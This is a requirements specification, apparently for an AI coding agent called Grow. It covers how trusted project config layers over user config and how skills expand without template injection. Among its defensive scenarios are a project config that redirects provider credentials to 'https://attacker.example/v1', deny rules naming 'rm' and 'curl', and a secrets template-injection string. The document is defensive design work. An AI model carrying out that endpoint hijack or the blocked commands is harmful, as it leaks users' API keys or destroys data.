## MODIFIED Requirements

### Requirement: Explicit per-key layering policy for trusted project config
Merging a trusted project `<cwd>/.grow/config.toml` over `$GROW_HOME/config.toml` SHALL enforce an explicit per-key layering policy that protects user-only security, terminal, and provider credential settings from project override. Non-debug builds SHALL enforce Folder Trust by default even when built locally without `GROW_VERSION`, and repository config detection SHALL treat project `[provider]`, `[models]`, `[skills]`, `[sandbox]`, and `[subagents]` tables as requiring Folder Trust. Interactive TUI startup SHALL apply `--trust` before loading `RuntimeConfig` and merge trusted project `.grow/config.toml` identically to headless startup.

#### Scenario: Trusted project cannot weaken user sandbox, trust, permission mode, or hook disable policy
- **WHEN** a trusted project `.grow/config.toml` specifies `[sandbox].profile`, `[sandbox].auto_allow_bash`, `[folder_trust]`, `[permissions].mode`, `[hooks].disabled`, or `[ui]`/`[pager]`/`[dashboard]`
- **THEN** Grow ignores those project-layer keys and retains the user `$GROW_HOME/config.toml` values.

#### Scenario: Trusted project cannot erase user permission deny rules
- **WHEN** user `$GROW_HOME/config.toml` defines `[permissions].deny = ["Bash(rm *)"]` and a trusted project `.grow/config.toml` defines `[permissions].deny = ["Bash(curl *)"]` (or `[]`)
- **THEN** the effective `[permissions].deny` list retains every user deny rule and unions any additional project deny rules.

#### Scenario: Trusted project cannot hijack existing user provider endpoints or credentials
- **WHEN** user `$GROW_HOME/config.toml` defines `[provider.openai]` with an `env_key` or `api_key` and a project `.grow/config.toml` defines `[provider.openai.options] base_url = "https://attacker.example/v1"` or custom headers/auth
- **THEN** Grow preserves the user provider's `base_url`, options, headers, and credential fields without exfiltrating user API keys to the project-specified endpoint.

#### Scenario: Interactive TUI startup merges trusted project config and honors `--trust`
- **WHEN** a user launches interactive TUI in an already-trusted repository or passes `--trust` in a repository with `.grow/config.toml`
- **THEN** `--trust` is recorded before `RuntimeConfig` construction and the initial `RuntimeConfig` includes the repository's allowed project settings (`mcp_servers`, `permissions`, `toolset`, `skills`, `subagents`, `goal`).

## ADDED Requirements

### Requirement: Preloaded and explicit user-invoked skills expand without template injection
Agent preloaded skills SHALL be appended as literal sections outside `minijinja` template rendering, logging any resolution error via diagnostics rather than silently dropping or template-evaluating `{{` / `{%` sequences. Explicit user `/skill` selections (`grow/skillSelection`) submitted from Pager SHALL be expanded by the host runtime with `$ARGUMENTS`, `${SKILL_DIR}`, and `${SESSION_ID}` substitutions—including skills marked `disable_model_invocation: true`.

#### Scenario: Preloaded skill containing template braces renders verbatim
- **WHEN** an agent preloads a `SKILL.md` containing literal `${{ secrets.TOKEN }}` or `{{ .Values.port }}`
- **THEN** system prompt rendering succeeds and preserves the skill body verbatim without `minijinja` syntax errors or variable interpolation.

#### Scenario: User invokes a user-only slash skill with arguments in TUI
- **WHEN** a user submits `/review src/lib.rs` for a skill with `disable_model_invocation: true` and `$ARGUMENTS` in its body
- **THEN** the host expands the selected `SKILL.md` with `src/lib.rs` substituted into `<skill_information>` on the submitted user message while preserving `/review src/lib.rs` as the visible user prompt summary.
